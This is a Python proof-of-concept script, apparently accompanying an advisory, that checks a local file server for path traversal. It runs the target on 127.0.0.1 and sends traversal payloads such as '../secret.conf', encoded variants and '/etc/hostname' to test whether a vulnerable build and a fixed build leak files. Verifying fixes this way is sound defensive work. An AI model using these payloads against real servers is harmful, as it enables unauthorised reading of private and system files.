#!/usr/bin/env python3
"""
poc.py

Proof of concept for PACG-2026-001 (path traversal in fileserve.py).

Starts the target on a random localhost port in a background thread,
requests a file outside the public directory, and reports whether the
server handed it over. Run it against both versions:

  python3 poc.py vulnerable_app/fileserve.py   # expected: VULNERABLE
  python3 poc.py fixed_app/fileserve.py        # expected: not vulnerable

Only ever talks to 127.0.0.1 on a port it opened itself.
"""

import importlib.util
import os
import socket
import sys
import threading
import urllib.error
import urllib.request
from http.server import HTTPServer


def load(path):
    spec = importlib.util.spec_from_file_location("target", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def main():
    if len(sys.argv) != 2:
        print(__doc__)
        return 2
    target = load(sys.argv[1])
    port = free_port()
    srv = HTTPServer(("127.0.0.1", port), target.Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()

    base = f"http://127.0.0.1:{port}/download?file="

    # Control: the intended use works on both versions.
    with urllib.request.urlopen(base + "report.txt", timeout=5) as r:
        assert r.status == 200
    print("control request for report.txt: 200 OK")

    # Attack: step one directory up and read a file that is not public.
    # The query parameter is percent encoded so the dots and slashes reach
    # the application layer intact.
    payloads = [
        "../secret.conf",
        "..%2fsecret.conf",
        "%2e%2e/secret.conf",
        "/etc/hostname",
    ]
    leaked = False
    for p in payloads:
        try:
            with urllib.request.urlopen(base + p, timeout=5) as r:
                body = r.read().decode(errors="replace").strip()
                print(f"  {p:<22} -> {r.status}  {body[:60]!r}")
                leaked = True
        except urllib.error.HTTPError as e:
            print(f"  {p:<22} -> {e.code}")

    srv.shutdown()
    print("\nresult:", "VULNERABLE, file outside public/ was served" if leaked else "not vulnerable")
    return 1 if leaked else 0


if __name__ == "__main__":
    sys.exit(main())
